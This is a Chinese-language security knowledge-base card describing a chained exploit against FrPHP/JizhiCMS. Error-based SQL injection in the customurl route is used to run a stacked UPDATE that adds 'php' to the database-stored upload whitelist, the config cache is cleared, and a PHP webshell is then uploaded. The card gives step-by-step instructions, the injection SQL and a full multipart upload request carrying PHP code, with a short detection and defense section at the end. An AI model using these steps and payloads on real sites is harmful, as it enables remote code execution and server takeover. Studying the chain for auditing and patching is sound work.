---
id: web-php-rce-frphp-cms-sqli-upload-whitelist-cache-php
title: FrPHP CMS 前台 customurl 报错注入改写数据库上传白名单：清 webconfig 缓存后上传 PHP getshell
type: scenario
domain: web
path: web/php/rce
technique: frphp-cms-sqli-update-filetype-cache-upload-php-webshell
tags:
- php
- cms
- sqli
- file-upload
- cache
- whitelist-bypass
- webshell
- rce
- jizhicms
- frphp
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1181
  verified_at: '2026-12-13T18:53:55+08:00'
  notes: 已对照原文全文与17张图核对：customurl find拼接报错注入、DBholder错误回显、jz_sysconfig id=21 fileType、sqlmap堆叠UPDATE追加php、缓存文件含php、Common/uploads.html上传one.php返回Public/Admin/202005143885.php均与图文一致；同链核对：既有后台配置页追加php卡为管理面入口，本卡以SQL注入作写库原语并含缓存刷新，不重复；无比赛名、无source字段
url: /docs/web/php/rce/web-php-rce-frphp-cms-sqli-upload-whitelist-cache-php/
draft: false
kb_aliases:
- SQL 注入改上传白名单
- fileType 白名单入库 getshell
- webconfig 缓存修改上传类型
- customurl 报错注入
- 上传后缀白名单存数据库
- 极致CMS SQL注入 getshell
---

## 一句话结论

当 CMS 把“允许上传的扩展名”存进数据库、再由缓存文件提供给上传接口做 `strpos(fileType, 后缀)` 校验时，前台一个普通 SQL 注入就能成为改配置的原语：在 `url` 参数上做报错注入并用堆叠语句 `UPDATE sysconfig SET data='…|php' WHERE id=<fileType 行>`，再清掉 webconfig 缓存（或等缓存过期）让上传接口读到新白名单，随后上传 `.php` 文件即落地 Web 目录 getshell。

## 原理

- **注入点**：`HomeController` 把 `REQUEST_URI` 去掉首字符后作为 `url` 值交给 `M('customurl')->find(['url'=>$url])`；`Model::find` 调用 `findAll`，对 conditions 数组逐项拼接 `{$key} = '{$value}'` 进 `SELECT ... WHERE`，值未转义/未预编译，`url` 中的单引号直接跳出字符串。
- **报错回显**：`DBholder::query` 执行失败时把 `$msg[2]`（PDO errorInfo 的 SQL 报错）与完整 SQL 一起输出（`Error_msg('数据库错误：'.$msg[2].end($this->arrSql))`），因此可直接构造报错注入；错误信息原文回显还会造成反射型 XSS。
- **白名单在数据库 + 文件缓存**：上传接口 `CommonController::uploads` 从 `$this->webconf['fileType']` 取允许后缀，`strpos($fileType, strtolower($pix)) === false` 即拒绝；`webConf()` 经 `getCache('webconfig')` 读取 `APP_PATH.'cache/data/'.md5('webconfig').'frphp'.md5('webconfig').'.php'`，`file_get_contents` 后 `substr($res,14)` 去掉文件头再 `json_decode`，按 `frcache_time`+mtime 判断过期。
- **为什么能 getshell**：`fileType` 是 `jz_sysconfig` 表中的一行数据；SQL 注入执行 `UPDATE ... SET data='pdf|jpg|jpeg|png|zip|rar|gzip|doc|docx|xlsx|php' WHERE id=21` 后，只要让缓存刷新（后台“清空缓存”或等 TTL 过期），`strpos($fileType,'php')` 为真，上传 `.php` 不再被拦；文件被保存为 `Public/Admin/<日期><随机>.php`，访问即执行。
- **成立条件**：PDO 允许堆叠语句（默认模拟预处理下 `PDO::query` 可执行多语句，sqlmap `--sql-shell` 可直接跑 UPDATE）；或虽有过滤但存在其它可写配置表的注入原语。

## 触发条件

- 目标为 FrPHP 框架的 CMS（路径特征 `/A/c/PluginsController.php`、`/FrPHP/lib/Model.php`、`/A/exts`，与极致CMS 同源），前台 `customurl` 路由可达。
- SQL 注入可执行堆叠 UPDATE（或用其它写库原语达到同样效果），且能定位存上传后缀的 sysconfig 行。
- 上传白名单来自可写缓存，缓存可被后台清空或按 TTL 过期；攻击者有后台会话或能触发生成缓存的配置保存动作。
- 上传接口存在可访问的落盘目录且 `.php` 可执行。

## 利用步骤

1. 确认注入：访问 `/static/default/assets/1'` 之类路径，观察页面返回的 SQL 语法错误与拼接后的语句。
2. 用 sqlmap 等工具跑 `--sql-shell`（或手工堆叠），执行 `UPDATE jz_sysconfig SET data='pdf|jpg|jpeg|png|zip|rar|gzip|doc|docx|xlsx|php' WHERE id=21;`，再用 SELECT 确认。
3. 登录后台点“清空缓存”（或保存一次配置触发重写缓存），使 `cache/data/<md5>frphp<md5>.php` 中 `fileType` 含 `php`。
4. 在后台上传接口 `/admin.php/Common/uploads.html` 上传 `one.php`（可加 `GIF89a` 头伪装），响应返回 `/Public/Admin/<日期><随机>.php`。
5. 访问该路径执行 PHP 代码，getshell。

## PoC

注入/改配置（sqlmap sql-shell）：

```sql
UPDATE jz_sysconfig SET data = 'pdf|jpg|jpeg|png|zip|rar|gzip|doc|docx|xlsx|php' WHERE id = 21;
```

上传：

```http
POST /admin.php/Common/uploads.html HTTP/1.1
Content-Type: multipart/form-data; boundary=----x
Cookie: PHPSESSID=<管理员会话>

------x
Content-Disposition: form-data; name="file"; filename="one.php"
Content-Type: image/jpeg

GIF89a
<?php phpinfo(); ?>
------x
Content-Disposition: form-data; name="tid"

1
------x--
```

响应 `{"url":"\/Public\/Admin\/202005143885.php","code":0}`，访问即回显 phpinfo。

## 变体与关联

- 同类“上传白名单存数据库”思路：后台配置页直接把后缀写库（见 [[web-php-rce-kitecms-admin-upload-ext-config-database-php-upload]]）；本卡的区别是用前台 SQL 注入作为写库原语，且需处理文件缓存刷新。
- SQL 注入本身是常规的数组值拼接注入（`WHERE key = '{$value}'`），报错回显在 `Error_msg` 中；错误页同时构成反射型 XSS。
- 缓存文件采用固定 `md5(str).frphp.md5(str).php` 命名、头部 14 字节用 `substr` 跳过——审计时看到这类 `getCache` 结构，应把“可由其它漏洞改写的数据”都视为可污染配置。
- 若堆叠语句被禁，可寻找同库内其它 UPDATE 原语（如后台配置保存、安装/升级接口）达到同样效果。

## 检测与防御

- 上传白名单使用代码内固定白名单，不要从数据库/缓存动态读取；必须动态时，对写配置的入口做严格鉴权与参数校验。
- SQL 访问层统一使用预处理参数绑定；`conditions` 数组的键与值都不能进入 SQL 拼接，禁止多语句执行（`PDO::MYSQL_ATTR_MULTI_STATEMENTS=false`）。
- 错误信息不向客户端回显 SQL 与堆栈；上传接口对内容、扩展名、落盘路径做二次校验，上传目录禁止解析 PHP。
- 监控 `sysconfig`/配置表被非后台路径更新的行为，以及上传后立即访问新 PHP 的请求。
